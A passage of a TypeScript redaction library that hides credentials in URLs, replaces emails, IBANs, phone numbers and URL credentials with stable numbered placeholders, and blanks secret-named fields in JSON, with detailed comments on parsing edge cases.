 * PATH, under a harmless parameter name, in a parameter separated by `;` or with an encoded name stays. Keys and tokens of
 * known shapes are the business of {@link redactText}: apply both, `redactText` first.
 */
export function redactUrlCredentials(text: string, opts: UrlCredentialOptions = {}): string {
  const strip = opts.mode === "strip";
  return text
    .replace(USERINFO, strip ? "$1" : "$1[redacted]@")
    .replace(QUERY_PAIR, (hit, lead: string, name: string) => (secretQueryName(name) ? `${lead}${name}=${strip ? "" : "[redacted]"}` : hit));
}

/** What {@link publicUrl} shows in place of an address it cannot take apart for certain. */
export const HIDDEN_ADDRESS = "(address not shown)";
/** A path piece longer than this can be the key of a gateway; base paths of providers are short words. */
const PATH_PART_MAX = 24;
// A `\` or `%` in the authority is read differently by different parsers: hidden. Inside `[…]` a `%` is an IPv6 zone.
const HOST_AND_PORT = /^(\[[0-9a-fA-F:.%]*\]|[^:@[\]\s\\%]*)(:\d*)?$/;

export interface PublicUrl {
  url: string;
  /** Something was left out: credentials, query, fragment, a long or key-shaped path piece, or the whole address. */
  trimmed: boolean;
}

function splitScheme(raw: string): [scheme: string, rest: string] {
  const m = /^((?:[a-z][a-z0-9+.-]*:)?\/\/)([\s\S]*)$/i.exec(raw.trim());
  return m ? [m[1] ?? "", m[2] ?? ""] : ["", raw.trim()];
}

/**
 * ONE address as it may be shown: scheme, host, port and short path pieces. Userinfo, query and fragment always go; a path
 * piece longer than 24 characters or shaped like a key becomes `…`. In doubt nothing shows ({@link HIDDEN_ADDRESS} behind the
 * scheme): an `@` behind the first `/`, `?`, `#` or `\\` can be a password with special characters, and so can a host that is none.
 *
 * **Limits:** a short secret in the path without a known shape shows. `user:12345` with no `@` cannot be told from host and port.
 */
export function publicUrl(raw: string): PublicUrl {
  const [scheme, rest] = splitScheme(raw);
  // A `\\` ends the authority for a browser (WHATWG), so it ends it here too; what stands behind one is never shown.
  const end = rest.search(/[/?#\\]/);
  let authority = end < 0 ? rest : rest.slice(0, end);
  const tail = end < 0 ? "" : rest.slice(end);
  const hidden: PublicUrl = { url: `${scheme}${HIDDEN_ADDRESS}`, trimmed: true };
  if (tail.includes("@") || tail.includes("\\")) return hidden;
  let trimmed = false;
  const at = authority.lastIndexOf("@");
  if (at >= 0) {
    authority = authority.slice(at + 1);
    trimmed = true;
  }
  if (!HOST_AND_PORT.test(authority) || redactText(authority).count > 0) return hidden;
  const cut = tail.search(/[?#]/);
  if (cut >= 0) trimmed = true;
  const path = (cut < 0 ? tail : tail.slice(0, cut))
    .split("/")
    .map((part) => {
      if (part.length <= PATH_PART_MAX && redactText(part).count === 0) return part;
      trimmed = true;
      return "…";
    })
    .join("/");
  return { url: `${scheme}${authority}${path}`, trimmed };
}

/** A label that looks like an address (a label left empty often falls back to the raw address) goes the way of
 *  {@link publicUrl}; every other label stays. */
export function publicLabel(label: string): string {
  return label.includes("://") || label.startsWith("//") || /:[^\s:]*@/.test(label) ? publicUrl(label).url : label;
}

function decoded(text: string): string {
  try {
    return decodeURIComponent(text);
  } catch {
    return text;
  }
}

/**
 * The strings in an address that are credentials, to hand to {@link redactKeys} so that an echo of them (a model name, an error
 * of a server) is masked: userinfo, password, the user when the password is empty or `x-oauth-basic` (there the user IS the
 * token), every query value, fragment values with a name; each also percent-decoded when that differs. No duplicates, no empty
 * ones. `redactKeys` passes over entries shorter than 8 characters.
 */
export function urlSecrets(url: string): string[] {
  const [, rest] = splitScheme(url);
  const authority = rest.split(/[/?#]/)[0] ?? "";
  let at = authority.lastIndexOf("@");
  // A password with an unencoded `/`, `?` or `#` ends the authority early; what stands there then is no host and port.
  if (at < 0 && !HOST_AND_PORT.test(authority)) at = rest.lastIndexOf("@");
  const userinfo = at < 0 ? "" : rest.slice(0, at);
  const colon = userinfo.indexOf(":");
  const password = colon < 0 ? "" : userinfo.slice(colon + 1);
  const user = colon >= 0 && (password === "" || password === "x-oauth-basic") ? userinfo.slice(0, colon) : "";
  const hash = rest.indexOf("#");
  const query = (hash < 0 ? rest : rest.slice(0, hash)).split("?").slice(1).join("?");
  const fragment = hash < 0 ? "" : rest.slice(hash + 1);
  const value = (pair: string): string => pair.slice(pair.indexOf("=") + 1);
  const found = [userinfo, password, user, ...query.split("&").map(value), ...fragment.split("&").filter((p) => p.includes("=")).map(value)];
  return [...new Set(found.flatMap((s) => [s, decoded(s)]))].filter((s) => s !== "");
}

// ---- PII with stable numbering ------------------------------------------------------------

export type PiiLabel = "EMAIL" | "IBAN" | "PHONE" | "URLCRED" | "CUSTOM";

// The patterns of llm-lab/src/core/redact_pii.ts, in meaning unchanged except IBAN and URLCRED (a differential test pins that). URLCRED (Welle 47) reads
// every userinfo, a token alone too (`//token@host`); llm-lab's read `user:password@` only. The EMAIL pattern
// has a lead more (the character in front, group 1, kept; the hit is group 2): without it every start inside a long
// run of local-part characters scans to the end of the run, quadratic; the leftmost start of a run is the only one that
// can succeed, so the matches are the same. It was a lookbehind up to 0.58.0, see `LEAD_RULES`.
//
// IBAN carries a lead too, but there it CHANGES what is read (Welle 36, kp2c; same cause as the secret rules of 0.79.1): llm-lab's `\b` before the two
// capitals is no boundary after a word character, so `iban_DE89370400440532013000` kept its `DE` and the digits went as a PHONE by accident, no IBAN
// label. The lead (the character in front, kept) is read as: the start, or anything that is NOT a capital letter and NOT a digit. So a hit now also starts
// behind `_` and behind a lowercase letter (`iban_DE89…`, `ibanDE89…`), the places the old pattern could not read, and nowhere else changes (the
// differential test pins that: the texts that differ all have an IBAN-shaped hit behind `_` or a lowercase letter). What it must not cut, and why a
// capital or a digit in front stays unread: the sixteen to thirty characters are then the tail of a longer capital/digit token (an ID, a serial number,
// a base32 or hex string, `ORDER2024DE89…`, `X1DE89…`); reading the tail would blank the middle of a token that is not an IBAN. The closing `\b` stays.
// No lookbehind (iOS Safari before 16.4). Linear: every attempt reads a lead character, two capitals, two digits and at most ~40 more characters.
/** The four patterns of {@link createPiiRedactor}, shared (additive export, Welle 36, kp2d) with `pii-detect`, which reads the same shapes and adds the checks (IBAN check
 *  digits, phone normalisation). The regular expressions are GLOBAL and so carry `lastIndex`: copy one (`new RegExp(re.source, re.flags)`) before you run it. EMAIL and IBAN
 *  have a lead group (the character in front, group 1) and the hit as group 2. */
export const PII_PATTERNS: readonly (readonly [Exclude<PiiLabel, "CUSTOM">, RegExp])[] = [
  ["EMAIL", /(^|\\(?:[ntrbf]|u00(?:[0-2][0-9a-fA-F]|3[a-fA-F]|40|5[b-fB-F]|60|7[b-fB-F])|u202[89])|[^A-Za-z0-9._%+-])([A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,})/g],
  ["IBAN", /(^|[^A-Z0-9])([A-Z]{2}\d{2}(?:[ ]?[A-Za-z0-9]{4}){2,7}(?:[ ]?[A-Za-z0-9]{1,4})?\b)/g],
  ["PHONE", /(?:\+\d{1,3}[ /-]?)?(?:\(?\d{2,5}\)?[ /-]?)\d{3,}(?:[ -]?\d{2,})+/g],
  ["URLCRED", /\/\/[^\s/?#"<>`]+@/g],
];

export interface PiiRedactorOptions {
  /** Terms of the caller (names, project words), replaced as `CUSTOM`. Trimmed; empty and duplicate ones dropped; the
   *  longest first, so a term that is a prefix of another does not cut it. Case-sensitive. */
  extra?: readonly string[];
  /** The placeholder for the `n`-th distinct value of `label`. Default `[LABEL_n]` (`[EMAIL_1]`). */
  format?: (label: PiiLabel, n: number) => string;
}

export interface PiiRedactor {
  /** Replaces the PII in `text`. The same value gets the same placeholder in EVERY call of this redactor — an address
   *  in the prompt, in the answer and in a correction text all read `[EMAIL_1]`; two separate runs could not promise
   *  that. Numbering is per label, from 1. */
  text(text: string): string;
}

/** A redactor with ONE set of placeholders over everything that runs through it. Hand it the text fields of a record
 *  (never the serialised record: ids, timestamps and latencies are digit groups the phone pattern would hit and
 *  damage unnoticed). Order: EMAIL, IBAN, PHONE, URLCRED, then the extra terms, each over the result of the one before —
 *  so an extra term that occurs inside a placeholder (`EMAIL`) corrupts it; choose terms that cannot, and credentials in a
 *  URL with a dotted host (`https://user:pw@host.example`) are taken as an e-mail address (`user:[EMAIL_1]`) before
 *  URLCRED sees them, as in the original.
 *
 *  Placeholders are not restorable: this is for data that leaves for good (traces, datasets). For text whose answer is
 *  written back use {@link createRedactionSession}. Origin: llm-lab `createPiiRedactor`; the record wrapper
 *  (`TraceRecord`) stays there. */
export function createPiiRedactor(opts: PiiRedactorOptions = {}): PiiRedactor {
  const format = opts.format ?? ((label: PiiLabel, n: number): string => `[${label}_${n}]`);
  const seenByLabel = new Map<PiiLabel, Map<string, string>>();
  const seenFor = (label: PiiLabel): Map<string, string> => {
    const seen = seenByLabel.get(label);
    if (seen) return seen;
    const created = new Map<string, string>();
    seenByLabel.set(label, created);
    return created;
  };
  const customs = [...new Set((opts.extra ?? []).map((t) => t.trim()).filter((t) => t !== ""))].sort((a, b) => b.length - a.length);
  const customRe = customs.length > 0 ? new RegExp(customs.map(escapeRegExp).join("|"), "g") : null;

  const replaceAll = (text: string, label: PiiLabel, re: RegExp): string => {
    const seen = seenFor(label);
    const token = (hit: string): string => {
      const known = seen.get(hit);
      if (known !== undefined) return known;
      const created = format(label, seen.size + 1);
      seen.set(hit, created);
      return created;
    };
    return label === "EMAIL" || label === "IBAN" ? text.replace(re, (_m, lead: string, hit: string) => lead + token(hit)) : text.replace(re, token);
  };

  return {
    text(text: string): string {
      if (text === "") return text;
      let out = text;
      for (const [label, re] of PII_PATTERNS) out = replaceAll(out, label, re);
      return customRe ? replaceAll(out, "CUSTOM", customRe) : out;
    },
  };
}

// ---- fields -----------------------------------------------------------------------------

export type Json = null | boolean | number | string | Json[] | { [key: string]: Json };

function isJsonObject(v: unknown): v is { [k: string]: Json } {
  return typeof v === "object" && v !== null && !Array.isArray(v);
}

function getAt(root: Json | null, path: readonly string[]): Json | undefined {
  let cur: Json | undefined = root ?? undefined;
  for (const seg of path) {
    if (!isJsonObject(cur) || !Object.prototype.hasOwnProperty.call(cur, seg)) return undefined;
    cur = cur[seg];
  }
  return cur;
}

const NAME_PATTERNS = ["apikey", "api_key", "api-key", "token", "secret", "password", "credential", "cookie", "email"];
// "author" bleibt frei, "authorization"/"authorize" nicht: `auth` zählt, außer vor "or" ohne folgendes "iz" (Review 2026-10-03, authorization-Fall).
const AUTH = /auth(?!or(?!iz))/;
/** Placeholder `redactFields` writes in place of a secret value. */
export const REDACTED = "🔒";

/** Spec § 11: Teilstring im kleingeschriebenen Namen. Allein nie ausreichend — siehe isSecretValue. */
export function isSecretName(name: string): boolean {
  const l = name.toLowerCase();
  return AUTH.test(l) || NAME_PATTERNS.some((p) => l.includes(p));
}

/** Name passt UND Wert ist nicht-leerer Text oder Objekt/Liste (ganzer Teilbaum). */
export function isSecretValue(name: string, value: Json | undefined): boolean {
  if (value === undefined || value === null || !isSecretName(name)) return false;
  if (typeof value === "string") return value.length > 0;
  return typeof value === "object";
}

/** Ein Pfad ist geheim, wenn irgendein Abschnitt auf dem Weg ein geheimer Wert ist. */
export function isSecretPath(root: Json | null, path: readonly string[]): boolean {
  for (let i = 0; i < path.length; i++) {
    const seg = path[i];
    if (seg !== undefined && isSecretValue(seg, getAt(root, path.slice(0, i + 1)))) return true;
  }
  return false;
}

/** Options of {@link redactFields}. */
export interface RedactFieldsOptions {
  /** Text rules applied to EVERY string leaf that the name rule did not already blank (a key in a field with an innocent name: a description,
   *  a note, a template; `key_sk-proj-…`, `my_AKIA…`, `x_Bearer …`). Pass {@link SECRET_REDACT_RULES} for the secret patterns of the kit; absent = names only
   *  (the old behaviour). The rules are the caller's: a `user-regex` rule over foreign text is the caller's cost to bound, each leaf is scanned once. */
  text?: RedactRules;
}

/** `name`, or `name#2`, `name#3` … when `obj` already owns it: two names that collapse to the same rewritten text must not lose a value. */
function uniqueName(obj: object, name: string): string {
  if (!Object.prototype.hasOwnProperty.call(obj, name)) return name;
  for (let i = 2; ; i++) {
    const n = `${name}#${i}`;
    if (!Object.prototype.hasOwnProperty.call(obj, n)) return n;
  }
}

/** Copy of `value` with every secret value replaced by {@link REDACTED}; `redacted` lists the
 *  dotted paths replaced. The input is not mutated.
 *
 *  With `opts.text` the string leaves are scanned as well (Welle 40, order of settings-assistant `redact-values.ts`, which carried this walk locally):
 *  a leaf with at least one hit is rewritten by {@link redactText} and its path is reported. `redacted` lists the NAME hits first, then the TEXT hits,
 *  each in walk order. A path appears once: a leaf blanked by name is {@link REDACTED}, no text rule reads it again. A top-level string reports the path `""`.
 *
 *  Property NAMES (Welle 45): with `opts.text` the name of every property is read by the same rules. A key-shaped name (`sk-proj-…` as the key of a provider
 *  map) is rewritten (`[redacted-token]`); the rewritten name is what the output, the child paths and `redacted` carry, so the original never leaves the
 *  function. Two names that collapse to the same text stay two entries (`name`, `name#2`). A name blanked by the name rule is rewritten the same way when it is key-shaped (`auth_sk-proj-…`). */
export function redactFields(value: Json, opts: RedactFieldsOptions = {}): { value: Json; redacted: string[] } {
  const redacted: string[] = [];
  const textHits: string[] = [];
  const rules = opts.text;
  const walk = (v: Json, path: string[]): Json => {
    if (typeof v === "string") {
      if (!rules) return v;
      const r = redactText(v, rules);
      if (r.count > 0) textHits.push(path.join("."));
      return r.text;
    }
    if (Array.isArray(v)) return v.map((x, i) => walk(x, [...path, String(i)]));
    if (!isJsonObject(v)) return v;
    const out: { [k: string]: Json } = {};
    for (const [k, x] of Object.entries(v)) {
      // Welle 45 (k1): the NAME is text too. A key-shaped property name (`sk-proj-…` as a key of a provider map) is rewritten by the same rules, also when
      // the name rule blanks the value (`auth_sk-proj-…`); the unique rewritten name is what the output, the child paths and the report carry.
      let name = k;
      let nameHit = false;
      if (rules) {
        const r = redactText(k, rules);
        if (r.count > 0) { name = r.text; nameHit = true; }
      }
      const unique = uniqueName(out, name);
      // defineProperty statt Zuweisung: ein geparster Schlüssel "__proto__" bleibt Datum und setzt keinen Prototyp.
      if (isSecretValue(k, x)) { Object.defineProperty(out, unique, { value: REDACTED, enumerable: true, writable: true, configurable: true }); redacted.push([...path, unique].join(".")); continue; }
      if (nameHit) textHits.push([...path, unique].join("."));
      Object.defineProperty(out, unique, { value: walk(x, [...path, unique]), enumerable: true, writable: true, configurable: true });
    }
    return out;
  };
  const result = walk(value, []);
  return { value: result, redacted: [...redacted, ...textHits] };
}
